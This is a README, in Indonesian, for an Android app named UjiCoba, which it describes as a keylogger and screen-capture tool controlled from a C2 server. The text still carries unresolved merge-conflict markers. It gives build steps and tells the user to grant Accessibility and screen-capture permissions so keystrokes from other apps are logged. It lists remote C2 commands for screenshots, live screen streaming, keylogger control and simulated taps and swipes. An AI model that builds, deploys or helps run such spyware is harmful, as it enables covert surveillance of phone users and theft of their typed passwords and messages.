<<<<<<< HEAD
# UjiCoba — Keylogger + Screen Capture (Stabil)

- Package: com.ujicoba
- Label: UjiCoba
- C2: http://192.168.1.3:4444
=======
# UjiCoba — Keylogger + Screen Capture (Stabil + C2 CLI)

- Package: com.ujicoba
- Label: UjiCoba
- C2: http://10.0.0.5:8080
>>>>>>> 0f58d4c (fix 8)

## Build
Push ke GitHub -> Actions -> download `ujicoba-apk`.

## Jalankan C2
    python3 c2.py

## Uji
1. Install APK
2. Buka app -> allow notifikasi -> klik "Mulai Screen Capture" -> Start now
3. Klik "Buka Accessibility Settings" -> aktifkan "UjiCoba"
<<<<<<< HEAD
4. Ketik di app lain -> cek log di c2.py
=======
4. Di terminal c2.py, ketik perintah:
   - `screenshot` -> kirim 1 frame
   - `stream_start` -> stream layar terus-menerus
   - `stream_stop` -> stop stream
   - `keylog_start` / `keylog_stop` -> kontrol keylogger
   - `tap 500 1000` -> simulasi tap
   - `swipe 500 1500 500 500 300` -> simulasi swipe
>>>>>>> 0f58d4c (fix 8)
